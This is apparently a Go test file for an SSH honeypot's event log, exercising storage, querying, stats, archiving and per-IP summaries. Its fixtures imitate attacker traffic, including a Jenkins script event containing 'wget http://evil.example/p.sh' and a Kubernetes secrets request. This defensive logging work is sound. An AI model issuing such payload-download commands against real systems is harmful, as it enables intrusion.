package servicelog

import (
	"archive/tar"
	"compress/gzip"
	"encoding/json"
	"fmt"
	"io"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"ssh-honeypot/internal/loot"
)

func dayPath(dir, svc string, ts int64) string {
	return filepath.Join(dir, time.Unix(ts, 0).UTC().Format("2006-01-02"), svc+".jsonl")
}

func TestSessionEvents(t *testing.T) {
	dir := t.TempDir()
	l, err := Open(dir)
	if err != nil {
		t.Fatal(err)
	}
	base := time.Date(2021, 1, 15, 10, 0, 0, 0, time.UTC).Unix()
	events := []Event{
		{Time: base, Service: "ssh", RemoteIP: "1.2.3.4", Method: "handshake", ConnID: "conn1", Body: "SSH-2.0-Go"},
		{Time: base + 2, Service: "ssh", RemoteIP: "1.2.3.4", Method: "command", Path: "uname", ConnID: "conn1", Extra: map[string]string{"session_id": "sid1"}},
		{Time: base + 1, Service: "ssh", RemoteIP: "1.2.3.4", Method: "password", Path: "root", ConnID: "conn1", Extra: map[string]string{"session_id": "sid1"}},
		{Time: base + 86400, Service: "ssh", RemoteIP: "1.2.3.4", Method: "command", Path: "other", Extra: map[string]string{"session_id": "sid2"}},
	}
	for _, ev := range events {
		if err := l.Write(ev); err != nil {
			t.Fatal(err)
		}
	}
	got, err := l.SessionEvents("ssh", "sid1", "conn1", 0)
	if err != nil {
		t.Fatal(err)
	}
	if len(got) != 3 || got[0].Method != "handshake" || got[1].Method != "password" || got[2].Path != "uname" {
		t.Fatalf("session events = %+v", got)
	}
	got, err = l.SessionEvents("ssh", "sid2", "", 0)
	if err != nil || len(got) != 1 || got[0].Path != "other" {
		t.Fatalf("sid2 events = %+v err=%v", got, err)
	}
}

func TestSessionEventsSameSecondOrder(t *testing.T) {
	dir := t.TempDir()
	l, err := Open(dir)
	if err != nil {
		t.Fatal(err)
	}
	base := time.Date(2021, 1, 15, 10, 0, 0, 0, time.UTC).Unix()
	events := []Event{
		{Time: base, Service: "ssh", RemoteIP: "1.2.3.4", Method: "handshake", ConnID: "conn1", Body: "SSH-2.0-Go"},
		{Time: base, Service: "ssh", RemoteIP: "1.2.3.4", Method: "password", Path: "root", ConnID: "conn1", Extra: map[string]string{"session_id": "sid1"}},
		{Time: base, Service: "ssh", RemoteIP: "1.2.3.4", Method: "command", Path: "uname", ConnID: "conn1", Extra: map[string]string{"session_id": "sid1"}},
		{Time: base, Service: "ssh", RemoteIP: "1.2.3.4", Method: "command", Path: "uptime", ConnID: "conn1", Extra: map[string]string{"session_id": "sid1"}},
	}
	for _, ev := range events {
		if err := l.Write(ev); err != nil {
			t.Fatal(err)
		}
	}
	got, err := l.SessionEvents("ssh", "sid1", "conn1", base)
	if err != nil {
		t.Fatal(err)
	}
	if len(got) != 4 || got[0].Method != "handshake" || got[1].Method != "password" ||
		got[2].Path != "uname" || got[3].Path != "uptime" {
		t.Fatalf("same-second session order = %+v", got)
	}
}

func TestQueryReverseLargeFile(t *testing.T) {
	dir := t.TempDir()
	l, err := Open(dir)
	if err != nil {
		t.Fatal(err)
	}
	base := time.Date(2021, 1, 15, 10, 0, 0, 0, time.UTC).Unix()
	pad := strings.Repeat("x", 96)
	for i := 0; i < 2000; i++ {
		if err := l.Write(Event{
			Time:     base + int64(i),
			Service:  "ssh",
			RemoteIP: "1.2.3.4",
			Method:   "command",
			Path:     fmt.Sprintf("cmd-%04d %s", i, pad),
		}); err != nil {
			t.Fatal(err)
		}
	}
	got, err := l.Query(Filter{Service: "ssh", Limit: 10})
	if err != nil {
		t.Fatal(err)
	}
	if len(got) != 10 || got[0].Time != base+1999 || got[9].Time != base+1990 {
		t.Fatalf("newest 10 = %d events, first=%d last=%d", len(got), got[0].Time, got[len(got)-1].Time)
	}
	more, err := l.Query(Filter{Service: "ssh", Limit: 5, Offset: 10})
	if err != nil {
		t.Fatal(err)
	}
	if len(more) != 5 || more[0].Time != base+1989 || more[4].Time != base+1985 {
		t.Fatalf("offset 10 = %d events, first=%d last=%d", len(more), more[0].Time, more[len(more)-1].Time)
	}
}

func TestParseStatsLightLineFastPath(t *testing.T) {
	ev := Event{
		Time: 1797702000, Service: "telnet", RemoteIP: "203.0.113.9", Country: "BR", Status: 200, Method: "command",
		Path: "echo \"quoted\" \\ path", Body: strings.Repeat("x\\\"y", 4000), Response: "",
		Artifacts: []loot.Artifact{{Type: "url", Value: "http://example.test"}},
	}
	line, err := json.Marshal(ev)
	if err != nil {
		t.Fatal(err)
	}
	got, ok := parseStatsLightLine(line)
	if !ok {
		t.Fatal("fast parser rejected valid event")
	}
	if got.Time != ev.Time || got.Service != ev.Service || got.RemoteIP != ev.RemoteIP || got.Country != ev.Country || got.Status != ev.Status || got.Method != ev.Method {
		t.Fatalf("fast parser mismatch: %+v", got)
	}
	if len(got.Artifacts) != 1 || got.Artifacts[0].Type != "url" {
		t.Fatalf("fast parser artifacts = %+v", got.Artifacts)
	}
}

func TestStatsScannerLeavesPartialLine(t *testing.T) {
	path := filepath.Join(t.TempDir(), "events.jsonl")
	line1 := "{\"time\":100,\"service\":\"ssh\",\"remote_ip\":\"1.1.1.1\",\"method\":\"command\",\"status\":200}\n"
	line2 := "{\"time\":101,\"service\":\"ssh\",\"remote_ip\":\"1.1.1.1\",\"method\":\"command\",\"status\":200}\n"
	if err := os.WriteFile(path, []byte(line1+line2[:20]), 0o600); err != nil {
		t.Fatal(err)
	}
	var seen []statsLightEvent
	off, err := scanFileStatsLightFrom(path, 0, func(ev statsLightEvent) bool {
		seen = append(seen, ev)
		return true
	})
	if err != nil {
		t.Fatal(err)
	}
	if off != int64(len(line1)) || len(seen) != 1 {
		t.Fatalf("partial scan offset=%d seen=%d", off, len(seen))
	}
	f, err := os.OpenFile(path, os.O_APPEND|os.O_WRONLY, 0o600)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := f.WriteString(line2[20:]); err != nil {
		t.Fatal(err)
	}
	_ = f.Close()
	off, err = scanFileStatsLightFrom(path, off, func(ev statsLightEvent) bool {
		seen = append(seen, ev)
		return true
	})
	if err != nil {
		t.Fatal(err)
	}
	if off != int64(len(line1)+len(line2)) || len(seen) != 2 || seen[1].Time != 101 {
		t.Fatalf("completed scan offset=%d seen=%+v", off, seen)
	}
}

func TestStatsIncrementalCache(t *testing.T) {
	dir := t.TempDir()
	l, err := Open(dir)
	if err != nil {
		t.Fatal(err)
	}
	write := func(ts int64, country string) {
		t.Helper()
		if err := l.Write(Event{Time: ts, Service: "ssh", RemoteIP: "1.2.3.4", Country: country, Method: "password", Path: "root"}); err != nil {
			t.Fatal(err)
		}
	}
	write(100, "US")
	write(101, "DE")
	got, err := l.Stats(Filter{Service: "ssh"})
	if err != nil {
		t.Fatal(err)
	}
	if got.Total != 2 || got.ByCountry["US"] != 1 || got.ByCountry["DE"] != 1 {
		t.Fatalf("initial stats = %+v", got)
	}
	write(102, "US")
	write(103, "US")
	got, err = l.Stats(Filter{Service: "ssh"})
	if err != nil {
		t.Fatal(err)
	}
	if got.Total != 4 || got.ByCountry["US"] != 3 || got.TopIPs[0].Count != 4 {
		t.Fatalf("incremental stats = %+v", got)
	}
}

func TestWriteSeparateFilesAndQuery(t *testing.T) {
	dir := t.TempDir()
	l, err := Open(dir)
	if err != nil {
		t.Fatal(err)
	}
	events := []Event{
		{Time: 100, Service: "ssh", RemoteIP: "1.1.1.1", Method: "password", Path: "root", Body: "1234"},
		{Time: 200, Service: "ollama", RemoteIP: "2.2.2.2", Method: "GET", Path: "/api/tags"},
		{Time: 300, Service: "docker", RemoteIP: "3.3.3.3", Method: "POST", Path: "/containers/create", Body: "http://evil.example/x"},
		{Time: 400, Service: "jenkins", RemoteIP: "4.4.4.4", Method: "POST", Path: "/script", Body: "wget http://evil.example/p.sh"},
		{Time: 500, Service: "kubernetes", RemoteIP: "5.5.5.5", Method: "GET", Path: "/api/v1/secrets"},
	}
	for _, ev := range events {
		if err := l.Write(ev); err != nil {
			t.Fatal(err)
		}
	}
	for _, svc := range []string{"ssh", "ollama", "docker", "jenkins", "kubernetes"} {
		ts := events[0].Time
		switch svc {
		case "ollama":
			ts = 200
		case "docker":
			ts = 300
		case "jenkins":
			ts = 400
		case "kubernetes":
			ts = 500
		}
		if _, err := os.Stat(dayPath(dir, svc, ts)); err != nil {
			t.Fatalf("missing %s log: %v", svc, err)
		}
	}

	all, err := l.Query(Filter{}) // default limit 500, all services
	if err != nil {
		t.Fatal(err)
	}
	if len(all) != 5 || all[0].Time != 500 || all[4].Time != 100 {
		t.Fatalf("all = %+v", all)
	}
	if all[0].Fingerprint == "" {
		t.Fatal("missing fingerprint")
	}

	only, err := l.Query(Filter{Service: "ollama"})
	if err != nil {
		t.Fatal(err)
	}
	if len(only) != 1 || only[0].RemoteIP != "2.2.2.2" {
		t.Fatalf("ollama = %+v", only)
	}

	byIP, _ := l.Query(Filter{IP: "3.3."})
	if len(byIP) != 1 || byIP[0].Service != "docker" {
		t.Fatalf("ip = %+v", byIP)
	}

	byQ, _ := l.Query(Filter{Q: "EVIL.EXAMPLE"})
	if len(byQ) != 2 {
		t.Fatalf("q = %+v", byQ)
	}

	byDate, _ := l.Query(Filter{From: 200, To: 400})
	if len(byDate) != 3 || byDate[0].Time != 400 || byDate[2].Time != 200 {
		t.Fatalf("date = %+v", byDate)
	}

	limited, _ := l.Query(Filter{Limit: 2})
	if len(limited) != 2 || limited[0].Time != 500 || limited[1].Time != 400 {
		t.Fatalf("limit = %+v", limited)
	}
	paged, _ := l.Query(Filter{Limit: 2, Offset: 2})
	if len(paged) != 2 || paged[0].Time != 300 || paged[1].Time != 200 {
		t.Fatalf("offset = %+v", paged)
	}
}

func TestArchiveOldLogs(t *testing.T) {
	dir := t.TempDir()
	l, err := Open(dir)
	if err != nil {
		t.Fatal(err)
	}
	now := time.Now().UTC()
	oldDay := now.AddDate(0, 0, -2).Format("2006-01-02")
	keptDay := now.AddDate(0, 0, -3).Format("2006-01-02")
	today := now.Format("2006-01-02")
	oldTS := now.AddDate(0, 0, -2).Unix()
	keptTS := now.AddDate(0, 0, -3).Unix()
	for _, ev := range []Event{
		{Time: oldTS, Service: "ssh", RemoteIP: "1.1.1.1", Method: "command", Path: "uname"},
		{Time: keptTS, Service: "ssh", RemoteIP: "2.2.2.2", Method: "command", Path: "id"},
		{Time: now.Unix(), Service: "ssh", RemoteIP: "3.3.3.3", Method: "command", Path: "hostname"},
	} {
		if err := l.Write(ev); err != nil {
			t.Fatal(err)
		}
	}
	if err := os.MkdirAll(filepath.Join(dir, "archive"), 0o700); err != nil {
		t.Fatal(err)
	}
	sentinel := filepath.Join(dir, "archive", keptDay+".tar.gz")
	if err := os.WriteFile(sentinel, []byte("keep"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := l.ArchiveOldLogs(); err != nil {
		t.Fatal(err)
	}
	if _, err := os.Stat(filepath.Join(dir, oldDay)); !os.IsNotExist(err) {
		t.Fatalf("old day dir still exists: %v", err)
	}
	if _, err := os.Stat(filepath.Join(dir, today, "ssh.jsonl")); err != nil {
		t.Fatalf("today log missing: %v", err)
	}
	if b, err := os.ReadFile(sentinel); err != nil || string(b) != "keep" {
		t.Fatalf("existing archive overwritten: %q err=%v", b, err)
	}
	if _, err := os.Stat(filepath.Join(dir, keptDay, "ssh.jsonl")); err != nil {
		t.Fatalf("unarchived source day should remain: %v", err)
	}
	archive := filepath.Join(dir, "archive", oldDay+".tar.gz")
	f, err := os.Open(archive)
	if err != nil {
		t.Fatal(err)
	}
	defer f.Close()
	gz, err := gzip.NewReader(f)
	if err != nil {
		t.Fatal(err)
	}
	tr := tar.NewReader(gz)
	var archived string
	for {
		h, err := tr.Next()
		if err == io.EOF {
			break
		}
		if err != nil {
			t.Fatal(err)
		}
		if h.Name == oldDay+"/ssh.jsonl" {
			b, err := io.ReadAll(tr)
			if err != nil {
				t.Fatal(err)
			}
			archived = string(b)
		}
	}
	if !strings.Contains(archived, `"path":"uname"`) {
		t.Fatalf("archive missing old log content: %q", archived)
	}
	if err := l.Write(Event{Time: now.Unix(), Service: "ssh", RemoteIP: "4.4.4.4", Path: "after"}); err != nil {
		t.Fatalf("write after archive failed: %v", err)
	}
}

func TestFiltersAggregationStatsAndDossier(t *testing.T) {
	dir := t.TempDir()
	l, _ := Open(dir)
	base := int64(1700000000)
	events := []Event{
		{Time: base + 1, Service: "ollama", RemoteIP: "9.9.9.9", Country: "US", Method: "POST", Path: "/api/generate", Status: 200, Body: "prompt", Headers: map[string]string{"User-Agent": "Bot/1.0"}, Extra: map[string]string{"model": "llama3"}, Artifacts: []loot.Artifact{{Type: "url", Value: "http://x.example/a"}}},
		{Time: base + 2, Service: "ollama", RemoteIP: "9.9.9.9", Country: "US", Method: "POST", Path: "/api/generate", Status: 200, Body: "prompt", Headers: map[string]string{"User-Agent": "Bot/1.0"}, Extra: map[string]string{"model": "llama3"}},
		{Time: base + 3, Service: "ssh", RemoteIP: "9.9.9.9", Country: "US", Method: "password", Path: "root", Status: 200, Body: "secret", Extra: map[string]string{"username": "root"}},
	}
	for _, ev := range events {
		if err := l.Write(ev); err != nil {
			t.Fatal(err)
		}
	}
	got, err := l.Query(Filter{Country: "us", UserAgent: "bot/1", Method: "post", Extra: "model=llama", ArtifactType: "url", Status: 200})
	if err != nil || len(got) != 1 {
		t.Fatalf("filtered = %+v err=%v", got, err)
	}
	agg, _ := l.Query(Filter{Service: "ollama", Aggregate: true})
	if len(agg) != 1 || agg[0].Count != 2 || agg[0].FirstSeen != base+1 || agg[0].LastSeen != base+2 {
		t.Fatalf("aggregate = %+v", agg)
	}
	st, err := l.Stats(Filter{IP: "9.9.9.9"})
	if err != nil || st.Total != 3 || st.ByService["ollama"] != 2 || st.ByCountry["US"] != 3 {
		t.Fatalf("stats = %+v err=%v", st, err)
	}
	dos, err := l.IPSummary("9.9.9.9")
	if err != nil || dos.Total != 3 || dos.FirstSeen != base+1 || dos.LastSeen != base+3 || dos.ByService["ssh"] != 1 || len(dos.Artifacts) != 1 {
		t.Fatalf("dossier = %+v err=%v", dos, err)
	}
}
